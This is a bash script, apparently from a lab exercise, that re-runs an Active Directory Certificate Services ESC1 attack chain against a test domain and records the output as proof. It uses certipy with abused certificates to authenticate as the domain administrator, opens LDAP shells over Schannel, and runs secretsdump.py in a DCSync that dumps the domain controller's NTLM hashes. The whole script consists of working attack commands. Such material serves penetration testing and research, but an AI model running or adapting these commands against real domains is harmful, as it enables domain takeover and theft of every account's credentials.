#!/usr/bin/env bash
# W3 ESC1 proofs: the exact final commands, re-run so the transcript is clean.
set -u
LABEL="${1:-escfull}"
DC=10.0.0.10
WORK="$HOME/w3/esc1-$LABEL"
cd "$WORK" || exit 1

run() {
  echo "==================================================================="
  echo "\$ $*"
  echo "-------------------------------------------------------------------"
  "$@" 2>&1
  echo "[exit=$?]"
  echo
}

echo "### ESC1 proofs, label=$LABEL, $(date -u '+%Y-%m-%dT%H:%M:%SZ') UTC"
echo

echo "########## DCSync with the TGT from the UPN+SID ESC1 certificate ##########"
echo "(ccache obtained by: certipy auth -pfx b-upn-sid.pfx -dc-ip $DC)"
run env KRB5CCNAME="$WORK/administrator.ccache" bash -c \
  "timeout 240 secretsdump.py -k -no-pass -dc-ip $DC lab.local/administrator@dc01.lab.local -just-dc-ntlm | head -12"

echo "########## SID-URL-only certificate, PKINIT with the principal forced ##########"
run certipy auth -pfx c-sidonly.pfx -username administrator -domain lab.local -dc-ip "$DC" -ns "$DC"

echo "########## SID-URL-only certificate, Schannel (LDAP) ##########"
echo '$ echo whoami | certipy auth -pfx c-sidonly.pfx -ldap-shell'
echo 'whoami' | certipy auth -pfx c-sidonly.pfx -dc-ip "$DC" -ns "$DC" -ldap-shell 2>&1 | tail -8
echo

echo "########## UPN-only certificate over Schannel ##########"
echo '$ echo whoami | certipy auth -pfx a-upn.pfx -ldap-shell'
echo 'whoami' | certipy auth -pfx a-upn.pfx -dc-ip "$DC" -ns "$DC" -ldap-shell 2>&1 | tail -8
